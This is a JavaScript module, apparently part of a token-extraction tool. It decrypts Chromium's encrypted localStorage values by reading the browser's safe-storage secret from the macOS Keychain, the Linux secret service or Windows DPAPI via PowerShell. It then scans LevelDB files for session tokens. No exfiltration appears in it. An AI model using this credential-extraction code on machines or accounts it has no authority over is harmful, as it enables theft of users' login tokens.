/**
 * Decrypting Chromium's `os_crypt` values ("v10"/"v11" prefixed).
 *
 * Since Chrome 80 every localStorage value written by a Chromium browser is
 * encrypted, so a plaintext regex alone finds nothing on a current install.
 * Layout:
 *
 *   Linux / macOS : "v10" | AES-128-CBC(key, iv = 16 spaces)
 *                   key = PBKDF2-SHA1(safeStoragePassword, "saltysalt", 1003, 16)
 *   Windows       : "v10" | AES-256-GCM(key, nonce 12 bytes, tag = last 16 bytes)
 *                   key = DPAPI-unwrapped `os_crypt.encrypted_key` from Local State
 *
 * We do not parse the LevelDB record format. Instead every marker position is
 * probed with plausible ciphertext lengths and the plaintext is validated
 * against the token grammar - a wrong key or length never validates.
 */

import { execFileSync } from 'node:child_process';
import { createDecipheriv, pbkdf2Sync } from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';

import { extractTokens } from './tokens.js';

const IV = Buffer.alloc(16, 0x20);
const SALT = 'saltysalt';
const ITERATIONS = 1003;
const KEYCHAIN_TIMEOUT_MS = 120_000;

/**
 * @param {string} password
 * @returns {Buffer} 16-byte AES-128 key
 */
export function deriveKey(password) {
  return pbkdf2Sync(String(password), SALT, ITERATIONS, 16, 'sha1');
}

/**
 * Remove PKCS#7 padding if present, otherwise trailing NUL bytes.
 *
 * @param {Buffer} buf
 */
function stripPadding(buf) {
  if (buf.length === 0) return buf;
  const last = buf[buf.length - 1];
  if (last >= 1 && last <= 16 && last <= buf.length) {
    let valid = true;
    for (let i = buf.length - last; i < buf.length; i++) {
      if (buf[i] !== last) {
        valid = false;
        break;
      }
    }
    if (valid) return buf.subarray(0, buf.length - last);
  }
  let end = buf.length;
  while (end > 0 && buf[end - 1] === 0) end--;
  return buf.subarray(0, end);
}

/**
 * @param {Buffer} payload ciphertext without the 3-byte version marker
 * @param {Buffer} key
 * @returns {string|null}
 */
export function decryptCbc(payload, key) {
  if (payload.length === 0 || payload.length % 16 !== 0) return null;
  try {
    const decipher = createDecipheriv('aes-128-cbc', key, IV);
    decipher.setAutoPadding(false);
    const plain = stripPadding(Buffer.concat([decipher.update(payload), decipher.final()]));
    return plain.toString('utf8');
  } catch {
    return null;
  }
}

/**
 * @param {Buffer} payload nonce (12) + ciphertext + tag (16)
 * @param {Buffer} key 32 bytes
 * @returns {string|null}
 */
export function decryptGcm(payload, key) {
  if (payload.length < 12 + 16) return null;
  const nonce = payload.subarray(0, 12);
  const tag = payload.subarray(payload.length - 16);
  const ciphertext = payload.subarray(12, payload.length - 16);
  try {
    const decipher = createDecipheriv('aes-256-gcm', key, nonce);
    decipher.setAuthTag(tag);
    return Buffer.concat([decipher.update(ciphertext), decipher.final()]).toString('utf8');
  } catch {
    return null;
  }
}

/**
 * Positions (byte offsets of the ciphertext) of every os_crypt blob in a store.
 *
 * @param {string} text latin1 text of one LevelDB file
 * @returns {number[]}
 */
export function encryptedOffsets(text) {
  const offsets = [];
  for (const marker of ['v10', 'v11']) {
    let index = 0;
    while ((index = text.indexOf(marker, index)) !== -1) {
      offsets.push(index + marker.length);
      index += marker.length;
    }
  }
  return offsets;
}

/**
 * Decrypt every blob that yields a valid token.
 *
 * @param {string} text latin1 text of one LevelDB file
 * @param {{ key: Buffer, mode: 'cbc'|'gcm', maxLength?: number }} crypto
 * @returns {string[]} tokens
 */
export function decryptTokens(text, { key, mode, maxLength = 512 }) {
  if (!key || !key.length) return [];
  const tokens = new Set();
  const buffer = Buffer.from(text, 'latin1');

  for (const offset of encryptedOffsets(text)) {
    // CBC decryption is prefix-stable: a too-short window still decrypts to a
    // truncated prefix of the real value. So keep every window and keep the
    // longest valid token per blob instead of stopping at the first hit.
    let best = null;
    // GCM is authenticated, so only the true value length validates and we can
    // stop at the first hit; CBC needs the every-16-bytes scan described above.
    const step = mode === 'gcm' ? 1 : 16;

    for (let length = 16; length <= maxLength; length += step) {
      if (offset + length > buffer.length) break;
      const payload = buffer.subarray(offset, offset + length);
      const plain = mode === 'gcm' ? decryptGcm(payload, key) : decryptCbc(payload, key);
      if (!plain) continue;

      const found = extractTokens(plain);
      if (found.length === 0) continue;

      for (const candidate of found) {
        if (!best || candidate.token.length > best.length) best = candidate.token;
      }
      if (mode === 'gcm') break;
    }

    if (best) tokens.add(best);
  }

  return [...tokens];
}

/**
 * macOS: read the browser's safe-storage password from the login keychain.
 * This triggers a one-time Keychain prompt unless the user allowed access.
 *
 * @param {string} service
 * @returns {string|null}
 */
export function keychainPassword(service) {
  if (!service) return null;
  try {
    const out = execFileSync('security', ['find-generic-password', '-w', '-s', service], {
      encoding: 'utf8',
      stdio: ['ignore', 'pipe', 'ignore'],
      timeout: KEYCHAIN_TIMEOUT_MS,
    });
    return out.replace(/\r?\n$/, '') || null;
  } catch {
    return null;
  }
}

/**
 * Linux: ask the free desktop secret service (GNOME Keyring, KWallet).
 *
 * @param {string} app
 * @returns {string|null}
 */
export function secretServicePassword(app) {
  if (!app) return null;
  try {
    const out = execFileSync('secret-tool', ['lookup', 'application', app], {
      encoding: 'utf8',
      stdio: ['ignore', 'pipe', 'ignore'],
      timeout: 15_000,
    });
    return out.replace(/\r?\n$/, '') || null;
  } catch {
    return null;
  }
}

/**
 * Windows: unwrap the DPAPI-protected AES key from "Local State".
 *
 * @param {string} root user-data root
 * @returns {Buffer|null}
 */
export function dpapiKey(root) {
  const localState = path.join(root, 'Local State');
  let encryptedKey;
  try {
    const json = JSON.parse(fs.readFileSync(localState, 'utf8'));
    const encoded = json?.os_crypt?.encrypted_key;
    if (!encoded) return null;
    encryptedKey = Buffer.from(encoded, 'base64');
  } catch {
    return null;
  }

  // "DPAPI" magic prefix.
  const blob = encryptedKey.subarray(0, 5).toString('latin1') === 'DPAPI' ? encryptedKey.subarray(5) : encryptedKey;
  const script = [
    'Add-Type -AssemblyName System.Security;',
    '$b = [Convert]::FromBase64String($env:DTG_BLOB);',
    '$p = [System.Security.Cryptography.ProtectedData]::Unprotect($b, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser);',
    '[Convert]::ToBase64String($p)',
  ].join(' ');

  try {
    const out = execFileSync('powershell.exe', ['-NoProfile', '-NonInteractive', '-Command', script], {
      encoding: 'utf8',
      stdio: ['ignore', 'pipe', 'ignore'],
      env: { ...process.env, DTG_BLOB: blob.toString('base64') },
      timeout: 20_000,
    });
    const key = Buffer.from(out.trim(), 'base64');
    return key.length ? key : null;
  } catch {
    return null;
  }
}

/**
 * Resolve the decryption material for one store.
 *
 * @param {{ root: string, keychain: string, secretApp: string }} store
 * @param {{ platform?: string, password?: string|null, secretApp?: string }} [options]
 * @returns {{ key: Buffer, mode: 'cbc'|'gcm' }|null}
 */
export function resolveCrypto(store, options = {}) {
  const { platform = process.platform, password = null, secretApp = store.secretApp } = options;

  if (password) {
    return platform === 'win32' ? { key: dpapiKey(store.root), mode: 'gcm' } : { key: deriveKey(password), mode: 'cbc' };
  }

  if (platform === 'win32') {
    const key = dpapiKey(store.root);
    return key ? { key, mode: 'gcm' } : null;
  }

  if (platform === 'darwin') {
    const secret = keychainPassword(store.keychain);
    return secret ? { key: deriveKey(secret), mode: 'cbc' } : null;
  }

  const secret = secretServicePassword(secretApp);
  if (secret) return { key: deriveKey(secret), mode: 'cbc' };

  // Chromium's own fallback when no keyring is available.
  return { key: deriveKey('peanuts'), mode: 'cbc' };
}
